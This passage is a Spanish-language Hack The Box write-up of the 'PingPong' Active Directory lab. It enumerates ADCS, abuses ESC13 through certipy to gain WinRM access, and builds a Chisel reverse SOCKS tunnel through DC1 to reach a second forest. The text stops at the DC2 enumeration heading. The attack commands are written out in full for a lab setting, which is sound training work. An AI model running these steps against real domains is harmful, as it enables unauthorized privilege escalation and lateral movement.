---
title: "HTB Machine: PingPong"
date: 2026-12-02T17:00:00+01:00
description: "Writeup de PingPong, una Windows Insane de Hack The Box con dos bosques y el NTLM deshabilitado: ESC13, gMSA, escape de JEA, RBCD, MSSQL y ESC4, todo por Kerberos."
tags: ["HTB", "Active Directory", "Kerberos", "ADCS", "ESC13", "ESC4", "gMSA", "JEA", "RBCD", "MSSQL", "certipy", "BloodHound"]
toc: true
draft: false
---

| **Máquina** | **Dificultad** | **#** |
|---|---|---|
| PingPong | Insane | • **CVE:** `#N/A`<br>• **TECHNOLOGIES:** `Active Directory` `Kerberos` `Forest Trust` `ADCS` `gMSA` `JEA` `MSSQL` `WinRM` `LDAP` `SMB`<br>• **TOOLS:** `nmap` `netexec` `impacket` `evil-winrm` `evil-winrm-py` `certipy` `rusthound-ce` `bloodhound` `bloodyAD` `chisel` `proxychains` `kvno` `GodPotato`<br>• **TECHNIQUES & ATTACKS:** `ADCS ESC13` `Tunneling & Port forwarding` `DACL Abuse` `ReadGMSAPassword` `Pass-the-Key` `JEA Escape` `Credentials In Files` `RBCD (Resource-Based Constrained Delegation)` `xp_cmdshell Abuse` `SeImpersonatePrivilege Abuse` `DCSync` `ADCS ESC4` |

DOS \*\*\*\*\*\*\*\* SEMANAS RESOLVIENDO ESTO! Pero me ha encantado. Hacía tiempo que no resolvía algo tan complejo y cuando te hace click el coco ya va todo rodado pero \*\*\*\* cómo ha costado. Siempre me han gustado las intrusiones en varias fases y cuando vi que te daban directamente el primer usuario y consigues la shell y no hay flag ya dices: “esto va a ser jodido” y no me equivocaba. 

{{< nota >}}
**NOTA**: La IP de la máquina va cambiando a lo largo del writeup porque las capturas salen de tres instancias distintas. Hasta la enumeración con BloodHound es `10.129.90.150`, desde la explotación de ESC13 es `10.129.245.56` y en la de ESC4, `10.129.93.192`.
{{< /nota >}}

## Reconocimiento

### Escaneo de puertos

![](image-20261121-191813.png)

![](image-20261121-191835.png)

Lo que sale es un **controlador de dominio** de libro, `DC1` del dominio `ping.htb`, con su DNS, su Kerberos, su LDAP, su SMB, su RPC y el NTP por UDP. Fuera del guion quedan el **WinRM** del `5985` y un `2179` (`vmrdp`), que es el puerto por el que Hyper-V sirve la consola de sus máquinas virtuales, y eso quiere decir que este DC además tiene ese rol instalado y ya me huelo que detrás hay más máquinas.

### Resolución de nombres

Como paso de escribir el `/etc/hosts` a manini, tiro de [netexec](https://www.netexec.wiki/), que con `--generate-hosts-file` me deja en un fichero la línea ya montada con la IP, el FQDN, el dominio y el nombre del equipo.

```bash
netexec smb $target --generate-hosts-file hosts
```

![](image-20261121-192137.png)

El banner repite lo del escaneo (`dc1`, `ping.htb`) y trae un regalito, `(NTLM:False)`, o sea que alguien se ha tomado la molestia de apagar el NTLM y aquí va a tocar hacerlo todo por Kerberos. La línea que ha generado la pongo al principio de mi `/etc/hosts`.

```bash
cat hosts /etc/hosts | sudo sponge /etc/hosts
```

![](image-20261121-193206.png)

### Sincronización de reloj

Y hablando de Kerberos, el script `clock-skew` del escaneo ya avisaba de que entre el reloj del DC y el mío hay `7h59m59s` de diferencia, ocho horitas de nada.

![](image-20261121-195856.png)

{{< nota >}}
La cifra sale de comparar la hora que devuelve el servidor por SMB (las `03:16:13` del día 22 según `smb2-time`) con la de la máquina que lanza el escaneo. Las dos van en UTC, así que la zona horaria de mi equipo ya está descontada.

Kerberos mete la hora del cliente, cifrada, en cada petición de ticket, y el KDC [rechaza por defecto las que se alejan más de 5 minutos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/maximum-tolerance-for-computer-clock-synchronization) de la suya con un `KRB_AP_ERR_SKEW`. Está pensado para que nadie pueda reenviar más tarde una petición capturada.
{{< /nota >}}

Con ese desfase el KDC no me va a dar ni la hora (nunca mejor dicho), así que antes de nada pongo mi reloj al del DC.

```bash
sudo ntpdate dc1.ping.htb
```

![](image-20261121-200917.png)

## Credenciales iniciales

HTB entrega la máquina con las credenciales de una cuenta de dominio, `c.roberts` / `AssumedBreach123`.

![](image-20261121-200520.png)

Las pruebo contra SMB con `netexec` tal cual, por inercia, sabiendo que por defecto va con NTLM y que el banner ya me había avisado.

```bash
netexec smb dc1.ping.htb -u c.roberts -p AssumedBreach123
```

![](image-20261122-124448.png)

Y efectivamente, el DC me escupe un `STATUS_NOT_SUPPORTED`, que rechaza el método de autenticación antes de mirar siquiera la contraseña y me deja sin saber si es buena o mala, que una cosa es que te regalen las credenciales y otra que te dejen usarlas.

Bueno, pues con `-k` obligo a `netexec` a autenticarse por Kerberos y repito, primero contra SMB y luego contra LDAP.

```bash
netexec smb dc1.ping.htb -u c.roberts -p AssumedBreach123 -k
netexec ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k
```

![](image-20261122-124732.png)

Ahora sí salen los dos `[+]`. Entre una prueba y otra solo he cambiado el protocolo, así que **las credenciales son buenas** y de paso sé que el reloj ya está en hora.

### Configuración del cliente Kerberos

#### Generación de krb5.conf

A `netexec` no le ha hecho falta nada más porque trae su propio Kerberos, pero el resto de herramientas (`evil-winrm` la primera) tiran de la librería del sistema, y esa necesita un `/etc/krb5.conf` que le diga cuál es el realm y a qué KDC pedirle los tickets. Me lo ahorro también, porque el propio `netexec` lo genera con `--generate-krb5-file` y yo solo tengo que copiarlo a su sitio.

```bash
netexec smb dc1.ping.htb --generate-krb5-file krb5.conf
sudo cp krb5.conf /etc/krb5.conf
```

![](image-20261122-130818.png)

#### Canonicalización del nombre de host

Antes de usarlo le meto a `[libdefaults]` la opción [`dns_canonicalize_hostname = false`](https://web.mit.edu/kerberos/krb5-latest/doc/admin/conf_files/krb5_conf.html). El caso es que la librería, por defecto, canoniza el nombre del host con una resolución directa y otra inversa antes de montar el SPN del servicio, y como lo que salga de ahí no coincida con el nombre registrado en el dominio te quedas sin ticket y con cara de tonto. Desactivándola usa el nombre tal cual se lo paso y me quito de movidas.

El `sed` busca la cabecera `[libdefaults]` y mete la línea justo debajo, y con `-i.bak` me deja una copia del fichero anterior en `/etc/krb5.conf.bak` por si la lío. El `grep -A4` es solo para ver cómo ha quedado.

```bash
sudo sed -i.bak '/^\[libdefaults\]/a\    dns_canonicalize_hostname = false' /etc/krb5.conf
grep -A4 '^\[libdefaults\]' /etc/krb5.conf
```

![](image-20261122-131158.png)

La opción queda la primera de la sección, por delante de las tres que generó `netexec`.

{{< nota >}}
Para deshacer el cambio basta con quitar la línea con `sed` o restaurar la copia con `mv`.

```shell
sudo sed -i '/dns_canonicalize_hostname/d' /etc/krb5.conf
# o bien
sudo mv /etc/krb5.conf.bak /etc/krb5.conf
```
{{< /nota >}}

### Obtención del TGT

Ya con el cliente apañado le pido al KDC el **TGT** de `c.roberts` con [impacket-getTGT](https://github.com/fortra/impacket), que recibe las credenciales como `dominio/usuario:contraseña` y deja el ticket en un fichero `ccache`, de donde lo van a leer todas las herramientas que no se lo piden por su cuenta.

```bash
impacket-getTGT ping.htb/c.roberts:AssumedBreach123
```

![](image-20261122-133145.png)

El ticket queda guardado en `c.roberts.ccache`, en el directorio de trabajo.

### Acceso por WinRM

Con el ticket en la mano voy a por el `5985`, a ver si con este usuario tengo ya shell y me ahorro el resto. Tiro de [evil-winrm](https://github.com/Hackplayers/evil-winrm) con el host en `-i`, el realm en `-r` (que de paso le activa Kerberos) y el fichero del ticket en `-K`, en mayúscula.

```bash
evil-winrm -i dc1.ping.htb -r PING.HTB -K c.roberts.ccache
```

![](image-20261122-133330.png)

Pues no, no iba a ser tan fácil. La conexión muere con un `Invalid token was supplied` de GSSAPI, un error de esos que te dicen que algo ha fallado y te dejan a ti adivinar el qué. Antes de ponerme a tocar configuración a lo loco miro con `klist` qué hay ahora mismo en el fichero de tickets.

```bash
klist -c c.roberts.ccache
```

![](image-20261122-154701.png)

Además del TGT hay un ticket nuevo para `HTTP/dc1.ping.htb@PING.HTB`, que es el SPN de WinRM. O sea, que mi Kerberos está bien y el KDC me ha dado el ticket de servicio sin rechistar, con lo que el portazo viene después, y lo que entiendo es que el propio DC **rechaza la sesión porque la cuenta no tiene permiso para entrar por WinRM**.

En un DC, por defecto, por WinRM solo entran los administradores y los miembros de [Remote Management Users](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups#remote-management-users). Le pregunto al LDAP quién hay en ese grupo.

```bash
netexec ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --groups "Remote Management Users"
```

![](image-20261122-154805.png)

El grupo está vacío, `c.roberts` no está dentro (ni él ni nadie) y el portazo de antes cuadra.

## Enumeración de DC1

### DC1: LDAP - 389+/ TCP

#### Usuarios

Como me he quedado sin shell, toca hacer los deberes y enumerar el dominio por LDAP. Empiezo por los usuarios con `--users`, y con `--users-export` me guardo la lista de nombres en `users.txt`, que nunca se sabe.

```bash
netexec ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --users
netexec ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --users-export users.txt
```

![](image-20261122-160152.png)

Salen **25 usuarios**, y quitando las tres cuentas integradas (`Administrator`, `Guest` y `krbtgt`) el resto se reparte en dos tandas según la fecha en la que les pusieron la contraseña. La primera es del 28 de diciembre de 2025 y son 8 cuentas, `C.Roberts` entre ellas, todas con un puesto técnico de descripción. La segunda es del 17 de enero de 2026, con las 14 que quedan y sin descripción ninguna.

#### Grupos

Con los grupos pasa lo de siempre, que la lista viene hasta arriba de los que crea Windows por defecto y los que me interesan son los que ha creado alguien a mano. Los integrados llevan siempre descripción, así que guardo la salida en `groups.txt` (el `sed` le quita los códigos de color) y con un churro de `awk` me quedo con los que la tienen vacía.

```shell
netexec ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --groups | sed 's/\x1b\[[0-9;]*m//g' > groups.txt
awk -F'  +' '$6 ~ /^[0-9]+$/ && $7 == "" {printf "%-42s %s\n", $5, $6}' groups.txt
```

![](image-20261122-160731.png)

El filtro deja **5 grupos**: `IT`, `CA Managers`, `HR` y `Finance`, con 8, 3, 7 y 6 miembros, y un `TempWinRMAccess` vacío que, recién llevado el portazo del WinRM, tiene un nombre de lo más oportuno. Me lo apunto y saco los miembros de cada uno.

```shell
for g in "IT" "CA Managers" "HR" "Finance" "TempWinRMAccess"; do netexec ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --groups "$g"; done
```

![](image-20261122-161359.png)

`IT` son las 8 cuentas de la primera tanda, con `c.roberts` dentro, y `HR` y `Finance` se reparten 13 de las 14 de la segunda (la que se queda sin grupo es `W.Williams`). El que me descuadra es `CA Managers`, porque aquí salen 2 cuentas, `M.Wallace` y `P.Paul`, y el listado general decía que tenía 3 miembros.

Para pescar al que falta le pido directamente el atributo `member` del grupo con `--query`, que recibe un filtro LDAP y los atributos que quiero de vuelta.

```bash
netexec ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --query "(cn=CA Managers)" "member"
```

![](image-20261122-162628.png)

El tercero en cuestión es un objeto del contenedor [ForeignSecurityPrincipals](https://learn.microsoft.com/en-us/windows/win32/adschema/c-foreignsecurityprincipal) que por nombre tiene un SID, `S-1-5-21-2410575906-3092493790-2123333151-1124`. Estos objetos los crea Active Directory para poder meter en un grupo a **una cuenta de otro dominio**, y eso significa que en `CA Managers` hay alguien de fuera de `ping.htb`, cosa que ya huele a relación de confianza.

#### Relaciones de confianza

Lo compruebo por los dos lados: con `--get-sid` saco el SID de `ping.htb` para ver que efectivamente es otro, y con `--dc-list` enumero los controladores de dominio y las relaciones de confianza.

```bash
netexec ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --get-sid
netexec ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --dc-list
```

![](image-20261122-163044.png)

El SID de `ping.htb` es `S-1-5-21-750635624-2058721901-1932338391` y la parte de dominio del que salía en `CA Managers` es otra, o sea que esa cuenta viene de fuera seguro.

Y `--dc-list` me dice de dónde, porque hay una **relación de confianza con el dominio** `pong.htb`, cuyo controlador es `dc2.pong.htb` (ya sabemos de dónde sale el nombre de la máquina). Es bidireccional, o sea que las cuentas de cada dominio pueden autenticarse en el otro, y [de tipo bosque](https://learn.microsoft.com/en-us/entra/identity/domain-services/concepts-forest-trust) (`Forest Transitive`), lo que deja a `pong.htb` en un bosque aparte. Siendo el único dominio de confianza lo lógico es que la cuenta externa de `CA Managers` sea suya, pero lo apunto como supuesto hasta que pueda preguntarle a ese dominio.

Lo que ya me gusta menos son las direcciones, porque los dos controladores aparecen en la `192.168.2.0/24`, `192.168.2.1` para `dc1.ping.htb` y `192.168.2.2` para `dc2.pong.htb`. DC1 tiene por tanto una segunda interfaz en una red interna distinta de la `10.129.90.150` por la que entro yo, y **DC2 solo existe en esa red**, a la que desde mi equipo no llego ni de coña.

#### ADCS

De la lista de grupos me había quedado también con que `Cert Publishers`, que es donde Windows mete a las autoridades de certificación, tiene 1 miembro, y nadie se molesta en crear un `CA Managers` si no hay una CA que gestionar, así que en `ping.htb` tiene que haber **ADCS** ([Active Directory Certificate Services](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/active-directory-certificate-services-overview)). Y si hay ADCS hay que mirarlo sí o sí, porque sus certificados valen para autenticarse por Kerberos y las plantillas suelen venir configuradas regular.

Primero confirmo que hay una CA con el módulo `adcs` de `netexec`.

```bash
netexec ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k -M adcs
```

![](image-20261122-163445.png)

La hay, se llama `ping-DC1-CA` y vive en el propio `dc1.ping.htb`.

Para verle la configuración paso a [certipy](https://github.com/ly4k/Certipy), donde `find` enumera la CA y sus plantillas, `-vulnerable` deja solo las que tienen alguna debilidad conocida y `-stdout` lo saca por pantalla. El ticket va en `KRB5CCNAME` y con `-k` lo usa, y como aquí todo va por nombre le indico el servidor de la CA y el DC con `-target` y `-dc-host`, y la IP del DC con `-dc-ip`.

```bash
KRB5CCNAME=c.roberts.ccache certipy-ad find -vulnerable -stdout -k -target dc1.ping.htb -dc-host dc1.ping.htb -dc-ip 10.129.90.150
```

```console
KRB5CCNAME=c.roberts.ccache certipy-ad find -vulnerable -stdout -k -target dc1.ping.htb -dc-host dc1.ping.htb -dc-ip 10.129.90.150
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 35 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 13 enabled certificate templates
[*] Finding issuance policies
[*] Found 20 issuance policies
[*] Found 1 OID linked to a template
[*] Retrieving CA configuration for 'ping-DC1-CA' via RRP
[-] Failed to connect to remote registry: [Errno Connection error (192.168.2.1:445)] timed out
[-] Use -debug to print a stacktrace
[!] Failed to get CA configuration for 'ping-DC1-CA' via RRP: 'NoneType' object has no attribute 'request'
[!] Use -debug to print a stacktrace
[!] Could not retrieve configuration for 'ping-DC1-CA'
[*] Checking web enrollment for CA 'ping-DC1-CA' @ 'dc1.ping.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : ping-DC1-CA
    DNS Name                            : dc1.ping.htb
    Certificate Subject                 : CN=ping-DC1-CA, DC=ping, DC=htb
    Certificate Serial Number           : 6F8E726EEFA64B894CE82D498BC27632
    Certificate Validity Start          : 2026-04-20 18:54:41+00:00
    Certificate Validity End            : 2126-04-20 19:04:41+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Unknown
    Request Disposition                 : Unknown
    Enforce Encryption for Requests     : Unknown
    Active Policy                       : Unknown
    Disabled Extensions                 : Unknown
Certificate Templates
  0
    Template Name                       : TemporaryWinRM
    Display Name                        : Temporary WinRM
    Certificate Authorities             : ping-DC1-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectRequireDirectoryPath
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
                                          AutoEnrollment
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-12-23T17:19:28+00:00
    Template Last Modified              : 2025-12-27T21:12:15+00:00
    Issuance Policies                   : 1.3.6.1.4.1.311.21.8.5808481.4086498.12600997.2067446.8927163.214.489503.1996623
    Linked Groups                       : CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb
    Permissions
      Enrollment Permissions
        Enrollment Rights               : PING.HTB\Domain Admins
                                          PING.HTB\Domain Users
                                          PING.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : PING.HTB\Administrator
        Full Control Principals         : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Owner Principals          : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Dacl Principals           : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Property Enroll           : PING.HTB\Domain Admins
                                          PING.HTB\Domain Users
                                          PING.HTB\Enterprise Admins
    [+] User Enrollable Principals      : PING.HTB\Domain Users
    [!] Vulnerabilities
      ESC13                             : Template allows client authentication and issuance policy is linked to group 'CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb'.
```

De todo ese churro me quedo con que hay 1 CA y 35 plantillas, 13 de ellas habilitadas. Los campos de la CA salen como `Unknown` porque esa parte se lee por el registro remoto y `certipy`, muy obediente él, ha ido a buscarlo a la `192.168.2.1`, la interfaz interna del DC, que desde mi equipo no responde. Lo que dependa de la configuración de la CA se queda por tanto sin evaluar, pero las plantillas van por LDAP y están enteras.

Y solo hay una marcada, `TemporaryWinRM`, con **ESC13**. Vale para autenticarse (`Client Authentication: True`), puede inscribirse cualquiera de `Domain Users` y lleva una **política de emisión** vinculada al grupo `TempWinRMAccess`, el mismo que estaba vacío. Cuando te autenticas por Kerberos con un certificado de esa plantilla, el KDC te mete en el ticket el grupo vinculado y **te llevas sus permisos sin ser miembro**.

En `User Enrollable Principals` el propio `certipy` confirma que mi usuario puede pedirla a través de `Domain Users`. Lo del grupo vacío también tiene su explicación, porque Active Directory lo exige así para poder vincularlo a una política de emisión. La salida no dice qué permisos da el grupo, pero llamándose como se llama me juego una cerveza a que es **el acceso por WinRM que me faltaba**.

### DC1: BloodHound (Alternativa)

Todo esto se puede sacar también con [**BloodHound**](https://github.com/SpecterOps/BloodHound), que lo pinta en forma de grafo, y a mí me gusta tener las dos vistas. La recogida la hago con [rusthound-ce](https://github.com/g0h4n/RustHound-CE), con `-k` para usar el ticket de Kerberos, `--ldaps` para ir por LDAPS y `--zip` para que lo deje todo empaquetado y listo para importar.

```bash
KRB5CCNAME=c.roberts.ccache rusthound-ce -d ping.htb -k -f dc1.ping.htb --zip --ldaps
```

![](image-20261122-165759.png)

Con el zip importado busco a `c.roberts`. En "Member Of" le salen 7 grupos, aunque directos solo son `IT` y `Domain Users`, que es lo que ya había visto, y los otros cinco le llegan heredados.

![](image-20261122-171926.png)

"Outbound Object Control" enseña sobre qué tiene algún derecho la cuenta, y son 6 objetos que tienen que ver todos con ADCS: la CA y cinco plantillas en las que puede inscribirse, cuatro de las estándar de Windows (`User`, `UserSignature`, `ClientAuth` y `EFS`) y `TemporaryWinRM`. Permisos de escritura sobre usuarios, grupos o equipos no tiene ni uno, y estar en `IT` dentro de `ping.htb` le sirve de bien poco.

![](image-20261122-172246.png)

En "Pathfinding" le pido el camino desde `c.roberts` hasta `TempWinRMAccess` y lo resuelve en dos saltos, la pertenencia a `Domain Users` y una relación `ADCSESC13`, que BloodHound pinta cuando se dan las condiciones del abuso. Lo mismo que decía `certipy`, pero con dibujito.

![](image-20261122-172258.png)

La confianza con `pong.htb` aparece como un `CrossForestTrust`, y al buscar `pong` salen tres objetos de `PONG.HTB` que solo tienen SID. El acabado en `1124` es mi miembro externo de `CA Managers`, y el `1104` y el `1123` son nuevos y se van a quedar sin nombre hasta que pueda recoger el otro dominio.

![](image-20261122-174329.png)

Y como no me suelo fiar de una sola herramienta, le pregunto directamente al directorio con el `get writable` de [bloodyAD](https://github.com/CravateRouge/bloodyAD), que devuelve los objetos sobre los que la cuenta puede escribir algo.

```bash
KRB5CCNAME=c.roberts.ccache bloodyAD --host dc1.ping.htb -d ping.htb -k get writable
```

![](image-20261122-181015.png)

Salen cuatro objetos, los mismos que le saldrían a cualquier usuario de un dominio recién instalado: su propia cuenta, el objeto de `Authenticated Users` (`S-1-5-11`) y las dos zonas DNS, donde cualquiera autenticado puede crear registros. Cuadra con el grafo, y por permisos de escritura en `ping.htb` no hay nada que rascar.

Ojo, que este grafo solo tiene los datos de `ping.htb`. Si algún grupo de aquí tiene permisos sobre objetos de `pong.htb`, eso está guardado en el directorio del otro dominio y todavía no lo veo.

## Shell como c.roberts en DC1

### Explotación de ESC13

Bueno, pues con todo esto ya puedo ir a por el WinRM pidiendo un certificado de `TemporaryWinRM` con `c.roberts`, que puede por estar en `Domain Users`, y autenticándome con él para que el DC me añada `TempWinRMAccess` a la sesión.

La teoría de ESC13 (las políticas de emisión, los OID y el vínculo con el grupo) la tengo explicada en [su entrada del blog](https://ciberguenzas.github.io/posts/adcs-esc13/).

El certificado lo pido con `certipy-ad req`, con la CA en `-ca` y la plantilla en `-template`. Esta vez le añado `-target-ip` con la dirección de la CA, para que no se me vuelva a ir de excursión a la `192.168.2.1` como al enumerar.

```bash
KRB5CCNAME=c.roberts.ccache certipy-ad req -k -target dc1.ping.htb -target-ip 10.129.245.56 -dc-host dc1.ping.htb -dc-ip 10.129.245.56 -ca ping-DC1-CA -template TemporaryWinRM
```

![](image-20261128-110635.png)

La CA lo emite sin pedirle aprobación a nadie, a nombre de `C.Roberts@ping.htb`, y `certipy` me lo deja con su clave privada en `c.roberts.pfx`. Con ese fichero me autentico ante el KDC con `certipy-ad auth`, que usa [**PKINIT**](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pkca/d0cf1763-3541-4008-a75f-a577fa5e8c5b), la extensión de Kerberos que acepta un certificado en lugar de la contraseña.

```bash
certipy-ad auth -pfx c.roberts.pfx -dc-ip 10.129.245.56
```

![](image-20261128-110821.png)

El KDC lo acepta y `certipy` guarda el TGT nuevo en `c.roberts.ccache`, pisando el que tenía. De paso recupera el hash NT, que aquí me da bastante igual porque la contraseña ya me la habían dado. Ahora repito **exactamente el mismo comando** de `evil-winrm` que antes me dio el portazo, sin tocarle un parámetro, para que la única diferencia sea el ticket, y una vez dentro miro los grupos con `whoami /groups`.

```bash
evil-winrm -i dc1.ping.htb -r PING.HTB -K c.roberts.ccache
whoami /groups
```

![](image-20261128-111722.png)

Y entra. La sesión se abre como `c.roberts` y entre sus grupos está `PING\TempWinRMAccess`, el del SID acabado en `2602`, cuando en el directorio la cuenta sigue sin ser miembro. También aparece `NT AUTHORITY\This Organization Certificate` (`S-1-5-65-1`), que es el SID que Windows les pone a las sesiones autenticadas con certificado. `Remote Management Users` no sale por ningún lado, así que **el WinRM me lo está dando ese grupo** y la cerveza me la he ganado.

## Enumeración local de DC1

Ya con shell me voy derechito a por la flag de user y resulta que aquí no hay flag que valga, con lo que toca seguir mirando, y empiezo por los perfiles de usuario.

```powershell
ls C:\Users
```

![](image-20261128-112817.png)

Además de `Administrator`, `C.Roberts` y `Public` hay un perfil de `Pong_gMSA$`, una cuenta que no estaba entre los usuarios de `ping.htb`. Windows crea el perfil la primera vez que una cuenta inicia sesión en el equipo, así que por aquí ha pasado, y por el nombre apostaría a que es una **gMSA** ([Group Managed Service Account](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-managed-service-accounts/group-managed-service-accounts/group-managed-service-accounts-overview), una cuenta de servicio a la que el propio dominio le genera y le rota la contraseña) de `pong.htb` que entra en DC1 a hacer algo.

En `C:\ProgramData` hay además un directorio `JEA` con un único fichero, `JEA.pssc`, que es un [fichero de configuración de sesión](https://learn.microsoft.com/powershell/scripting/security/remoting/jea/session-configurations) de **JEA** ([Just Enough Administration](https://learn.microsoft.com/en-us/powershell/scripting/learn/remoting/jea/overview)). Con JEA se publican endpoints de PowerShell remoto capados, donde cada usuario tiene solo los comandos que el administrador le haya querido dar.

```powershell
cd C:\ProgramData\JEA
ls
type JEA.pssc
```

![](image-20261128-112857.png)

```powershell
@{

# Version number of the schema used for this document
SchemaVersion = '2.0.0.0'

# ID used to uniquely identify this document
GUID = 'e26939b6-819a-496e-be9a-dfb45427c765'

# ConfigurationName = 'restricted'

# Author of this document
Author = 'Administrator'

# Session type defaults to apply for this session configuration. Can be 'RestrictedRemoteServer' (recommended), 'Empty', or 'Default'
SessionType = 'RestrictedRemoteServer'
LanguageMode = 'ConstrainedLanguage'
}
```

El fichero define una sesión de tipo `RestrictedRemoteServer` en modo `ConstrainedLanguage`, y en una línea comentada aparece el nombre del endpoint, `restricted`. Blanco y en botella, lo más probable es que `Pong_gMSA$` entre en DC1 por ahí, así que **voy a por esa cuenta**, y como vive en el otro dominio primero necesito llegar a DC2 pasando por DC1.

## Tunneling hacia DC2

Según el `--dc-list`, `dc2.pong.htb` está en `192.168.2.2`, esa red a la que DC1 llega y yo no. Como ya tengo shell en DC1 lo uso de salida y monto un túnel con [**Chisel**](https://github.com/jpillora/chisel). En mi equipo arranco el servidor con `--reverse`, que permite que sea el cliente el que abra el túnel hacia atrás.

```bash
./chisel_1.12.0_linux_amd64 server --port 8081 --reverse
```

![](image-20261128-114503.png)

Subo el binario de Windows a `C:\ProgramData` por la misma sesión de WinRM y lo lanzo como cliente contra mi IP de la VPN. Con `R:socks` le pide al servidor un proxy **SOCKS5** inverso, que se queda escuchando en mi `127.0.0.1:1080` y saca por DC1 todo lo que yo le mande.

```powershell
upload chisel.exe C:\ProgramData\c.exe
C:\ProgramData\c.exe client 10.10.17.14:8081 R:socks
```

![](image-20261128-114717.png)

{{< nota >}}
**NOTA:** El `NativeCommandError` que aparece lo pinta PowerShell porque Chisel escribe sus mensajes por `stderr`, pero la línea `client: Connected` confirma que el túnel está levantado.
{{< /nota >}}

Para que `proxychains` use ese proxy comento con `sed` la entrada que trae por defecto en `/etc/proxychains4.conf`, guardando una copia en `.bak`, y añado al final la del túnel.

```shell
sudo sed -i.bak '/^socks[45]/s/^/#/' /etc/proxychains4.conf
echo 'socks5 127.0.0.1 1080' | sudo tee -a /etc/proxychains4.conf
```

![](image-20261128-114942.png)

Y para ver si el invento funciona lanzo `netexec` contra DC2 a través de `proxychains`, con `-q` para que no me ensucie la salida con sus mensajes.

```bash
proxychains -q netexec smb 192.168.2.2
```

![](image-20261128-115221.png)

DC2 contesta por el túnel, se presenta como `DC2` de `pong.htb` y trae el mismo `(NTLM:False)` que su primo, o sea que aquí tampoco me libro de Kerberos.

## Enumeración de DC2

### Autenticación desde ping.htb

Como Kerberos necesita el nombre del servidor para pedir el ticket, meto DC2 en el `/etc/hosts` con el mismo `--generate-hosts-file` que usé para DC1.

```bash
proxychains -q netexec smb 192.168.2.2 --generate-hosts-file hosts-dc2
cat hosts-dc2 /etc/hosts | sudo sponge /etc/hosts
cat /etc/hosts
```

![](image-20261128-120227.png)

El fichero queda con la entrada de DC2, `192.168.2.2 DC2.pong.htb pong.htb DC2`, por delante de la de DC1.

La cuenta `c.roberts` es de `ping.htb` y la confianza con `pong.htb` es bidireccional, así que debería poder autenticarme contra DC2 con ella. A `netexec` hay que indicarle el dominio de la cuenta con `-d`, porque por defecto la busca en el dominio del servidor.

```bash
proxychains -q netexec smb dc2.pong.htb -u c.roberts -p AssumedBreach123 -d ping.htb -k
```

![](image-20261128-120258.png)

El `[+] ping.htb\c.roberts` confirma que la cuenta vale también al otro lado de la confianza.

### Cliente Kerberos con dos realms

El `/etc/krb5.conf` que generé al principio solo conoce `PING.HTB` y ahora me hace falta también `PONG.HTB`. Cuando una cuenta de `ping.htb` quiere un servicio de `pong.htb`, el cliente le pide primero a su KDC un **TGT inter-realm** (`krbtgt/PONG.HTB@PING.HTB`) y con ese se va al KDC de `PONG.HTB` a por el ticket de servicio, así que tiene que saber encontrar a los dos. Esta vez `--generate-krb5-file` no me saca del apuro, porque escribe un único realm y me pisa el fichero. Guardo una copia y le añado el segundo realm a manini con `gedit`.

![](image-20261128-122500.png)

```ini
[libdefaults]
    default_realm = PING.HTB
    dns_lookup_kdc = false
    dns_lookup_realm = false
    dns_canonicalize_hostname = false
    rdns = false

[realms]
    PING.HTB = {
        kdc = dc1.ping.htb
        admin_server = dc1.ping.htb
        default_domain = ping.htb
    }
    PONG.HTB = {
        kdc = dc2.pong.htb
        admin_server = dc2.pong.htb
    }

[domain_realm]
    .ping.htb = PING.HTB
    ping.htb = PING.HTB
    .pong.htb = PONG.HTB
    pong.htb = PONG.HTB
```

Le he añadido el bloque `PONG.HTB` en `[realms]`, con `dc2.pong.htb` como KDC, y las dos líneas de `[domain_realm]` que mandan a ese realm los nombres de `pong.htb`. El KDC hay que ponérselo a mano porque con `dns_lookup_kdc = false` la librería no lo busca por DNS, y el `default_realm` se queda en `PING.HTB`, que es el de `c.roberts`.

{{< nota >}}
**NOTA**: `rdns = false` desactiva la resolución inversa durante la canonicalización del nombre de host. Según la [documentación de MIT Kerberos](https://web.mit.edu/KERBEROS/krb5-latest/doc/admin/conf_files/krb5_conf.html), no tiene efecto mientras `dns_canonicalize_hostname` esté en `false`.
{{< /nota >}}

### DC2: LDAP - 389+/ TCP

